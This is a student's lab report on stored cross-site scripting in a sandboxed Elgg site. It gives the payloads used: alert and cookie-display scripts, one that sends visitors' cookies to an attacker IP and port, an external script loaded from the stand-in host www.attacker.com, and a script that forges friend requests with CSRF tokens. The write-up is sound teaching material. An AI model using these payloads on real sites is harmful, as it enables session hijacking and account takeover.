# Lab 7 Report

This lab objective is to understand Cross-site scripting (XSS) and how this vulnerability makes it possible for attackers to inject malicious code (e.g. JavaScript) into victim's web browser.

## Question 1: Tasks 1-4 Implementation

### Task 1: Posting a Malicious Message to Display an Alert Window

**Objective:** embed a JavaScript program in Elgg profile, such that when another user views the profile (our profile), the JavaScript program will be executed and an alert window will be displayed.

The main goal of Task 1 is to display an alert window using the following JavaScript code:

```
<script>alert('XSS');</script>
```

This can be done by embeding the above code in our profile (e.g. in the description field), then any user who views our profile will see the alert window.

Procedure:

1. Login with user credentials

We decided to use `alice` and the corresponding password.

2. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile message](/docs/images/logbook7/edit_profile_message.png)
_Figure 1: Edit profile with alert message_

3. Login with another account (e.g. Boby)

Wasn't necessary, but to demonstrate that any user can see the alert by just seeing the Alice profile.

4. Search for Alice profile and click on it

On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.
Then it should display the alert on the user screen, as we can see by the image below.

![alert](/docs/images/logbook7/shown_alert.png)
_Figure 2: Browser alert displaying the injected message_

**Conclusion:** As we can see, the alert is shown on the user screen with the provided message `XSS`. We can manipulate the alert to show any message or even use different scripts causing more damage.

**Note on Using an External Script File:**

For longer JavaScript payloads exceeding the profile field's character limit, use an external script.

**Steps:**

1. Create a directory and malicious script file:

   ```sh
   mkdir ~/attacker
   cd ~/attacker
   echo 'alert("XSS external payload");' > script.js
   ```

2. Emulate hosting on a real server by adding to `/etc/hosts`:

   Add `127.0.0.1 www.attacker.com` to `/etc/hosts` (assuming a local server runs on port 8080).

3. Start a local HTTP server to serve the script:

   ```sh
   python3 -m http.server 8080
   ```

   This command starts a simple HTTP server on port 8080, emulating hosting the malicious script on a real web server. The server will serve the `script.js` file when requested via HTTP.

**Why correct:** Bypasses length restrictions while achieving the same XSS effect.

**Thought Process:** Embed `<script type="text/javascript" src="http://www.attacker.com:8080/script.js"></script>` in the brief description.

**Results:** Visitors see the alert, as with inline code.

![External script alert](/docs/images/logbook7/external_alert.jpg)

### Task 2: Posting a Malicious Message to Display Cookies

**Objective:** embed a JavaScript program in our Elgg profile, such that when another user views our profile, the user's cookies will be displayed in the alert window.

The main goal of Task 1 is to display an alert window with the visiting user's cookies. This can be done by changing the code of the JavaScript program from the previous task, using this code:

```
<script>alert(document.cookie);</script>
```

Procedure:

1. Login with user credentials

Login to Alice user again.

2. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile cookies](/docs/images/logbook7/edit_profile_cookies.png)
_Figure 3: Editing profile with the alert(document.cookie)_

3. Login with another account (e.g. Boby)

4. Search for Alice profile and click on it

Again:
On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.
Then it should display the alert on the user screen, as we can see by the image below.

![user cookies message](/docs/images/logbook7/cookies_alert.png)
_Figure 4: Browser alert displaying the visiting user's cookies_

**Conclusion:** As we can see, the alert is shown on the user screen with the user's cookies. This allowed the script to access sensitive information, such as session cookies, that belong to Bob.
Such vulnerability poses a serious security risk, as it can lead to session hijacking, account compromise, or further client-side attacks.

### Task 3: Stealing Cookies from the Victim’s Machine

**Objective:** embed a JavaScript program in our Elgg profile, such that when another user views our profile, the user's cookies will be sent in an HTTP request to the connection provided.

The main goal of Task 3 is to receive the victim's cookies when listening for a connection on a specified port. This can be done by changing the code of the JavaScript program from the previous task, using this code (skeleton):

```
<script>document.write('img src=http://<ip>:<port>?c='
                       + escape(document.cookie) + ' >');
</script>
```

To complete the script, we must determine our machine's IP address and specify the port number where we are listening.

Procedure:

1. Get the ip address of our machine

We first need to identify the IP address of our machine, which will replace the `<ip>` placeholder in the JavaScript code.

![get machine ip address](/docs/images/logbook7/get_ip.png)
_Figure 5: Determining the attacker's machine IP address_

2. Login with user credentials

Login to Alice user again

3. Go to Edit profile page and edit the Brief description field.

Paste the JavaScript code into the Brief description field saved the changes.

![edit profile to receive cookies script](/docs/images/logbook7/stealing_cookies_script.png)
_Figure 6: Editing profile with a script that sends cookies to the attacker's server_

3. Login with another account (e.g. Boby)

4. Search for Alice profile and click on it

Again:
On the search bar, search for Alice and press ENTER.
When the profile shows up click on it.

Once the victim loads Alice's profile, our machine receives the HTTP request containing the victim's cookies through netcat. Below we can see the actual request:

![receive cookies](/docs/images/logbook7/receiving_cookies.png)
_Figure 7: HTTP GET request received by the attacker's listener containing the victim's cookies_

We received a GET request with the victim's cookies in the header: `Elgg=5e3ttcsti8tvresntsslcsav37`

**Conclusion:** With this script, we can silently steal a victim's cookies using a simple XSS payload. Unlike the previous task, where the cookies were only displayed to the victim, this technique allows the attacker to collect them remotely without the victim's awareness.
This is particularly dangerous because stolen cookies can often be used to hijack user sessions, or gain unauthorized access to their accounts. Since the attacker triggers automatically whenever a victim views the infected profile, this can compromise multiple users, that could lead to severe security breaches.

### Task 4: Becoming the Victim's Friend

**Obejctive:** Write an XSS worm that adds our profile as a friend to any other user that visits our page.

The main goal of Task 4 is to make the victim's page follow our page. This can be done by writing a malicious JavaScript program that forges HTTP requests directly from the victim's browser. This XSS worm does not self-propagate.
We will use Samy's profile to perform this task.

Procedure:

1. Check how a legitimate user adds a friend in Elgg.

First we use the HTTP Header Live extension from Firefox to inspect the contents of any HTTP request message sent from the browser.
Below is an image with the request sent from the browser after clicking "Add friend" in Bob's profile.

![HTTP Header Live request sent](/docs/images/logbook7/http_header_request.png)
_Figure 8: HTTP Header Live extension showing the request_

As we can see, it was sent a GET request.
There we can see the path of the url sent and the security tokens. That will be important when we want to build our JavaScript code.

2. Write a JavaScript program to send out the same HTTP request.

We will use the following skeleton JavaScript provided from the Lab guide to write the complete one after.

```
<script type="text/javascript">
window.onload = function () {
   var Ajax=null;
   var ts="&__elgg_ts="+elgg.security.token.__elgg_ts; (1)
   var token="&__elgg_token="+elgg.security.token.__elgg_token; (2)

   //Construct the HTTP request to add Samy as a friend.
   var sendurl=...; //FILL IN

   //Create and send Ajax request to add friend
   Ajax=new XMLHttpRequest();
   Ajax.open("GET", sendurl, true);
   Ajax.send();
}
</script>
```

We need to complete the sendurl variable to complete the script. The sendurl should contain the url sent by the request when following a profile. Checking the request with HTTP Header Live we can see that the url is like this: `http://www.seed-server.com/action/friends/add?friend={id}`. The id is the number identification of the profile being followed.

2.1. Identify Samy's id.

We can see the Samy's id by logging in to another account, and add Samy's profile as a friend.
Inspecting the HTTP request we can see that the url sent is like this: `http://www.seed-server.com/action/friends/add?friend=59` (and the security tokens after). So we can conclude that the Samy's id is `59`.

2.2. Build the actual JavaScript code.

Now we can build the script by completing the sendurl variable. The code will be like this:

![JavaScript Worm](/docs/images/logbook7/worm_script.png)
_Figure 9: JavaScript code containing the XSS worm_

3. Edit Samy's About me

In Samy's profile, edit the `About me` field clicking on `Edit HTML` to enter in the Text mode.

![Edit Samy's profile](/docs/images/logbook7/edit_samy_profile.png)
_Figure 10: Editing Samy's profile with the JavaScript code_

4. Visit Samy's profile with another user

Now we just have to check if when visiting Samy's profile with another user, we automatically start following Samy.

4.1. Log in to Alice user

4.2. Enter Samy's profile

When entering Samy's profile it appears that nothing has changed, but when reloading the web page, the `Add friend` button changes to `Remove friend`. So we can see that the JavaScript code works as intended.

![Following Samy](/docs/images/logbook7/following_samy.png)
_Figure 11: Samy's profile with "remove friend" button (after reloading page)_

**Question 1: Explain the purpose of Lines (1) and (2), why are they needed?**

Line (1) reads the Elgg timestamp token and puts it in `ts` variable.
Line (2) reads the Elgg security token and puts it in `token` variable.

These tokens are needed on action URLs to protect agains CSRF. The website needs them to check if the requests are from the user and not from a malicious website.
The XSS payload can read these tokens from the page and append them to the attack URL so the server accepts the add friend action.

**Question 2: If the Elgg application only provide the Editor mode for the "About Me" field, i.e., you cannot switch to the Text mode, can you still launch a successful attack?**

To answer this question we inserted the JavaScript code in the Samy profile, but using the `Editor mode`. The image below represents the Samy's about me after inserting the JavaScript code.

![Samy's About Me using Editor mode](/docs/images/logbook7/editor_mode.png)
_Figure 12: Samy's profile About Me using Editor mode_

As we can see, the editor mode sanitizes the user input. So the JavaScript code gets displayed as plain text (not executed).
The Editor mode encodes the HTML by using the `&lt` and `&gt` tags to show the `<` and `>` as plain text, removing the actual meaning of the `script` tag. So the script is never executed and the request is never sent.
That would make impossible to launch an attack because it prevents XSS attacks by treating all user input as plain text, making it impossible to inject and execute JavaScript code.

## Question 2: What is the type of the XSS attack

All XSS attacks in these tasks are Stored XSS, because the malicious script is saved on the server, in this case, inside the user profile, and is automatically executed whenever another user views the infected page.
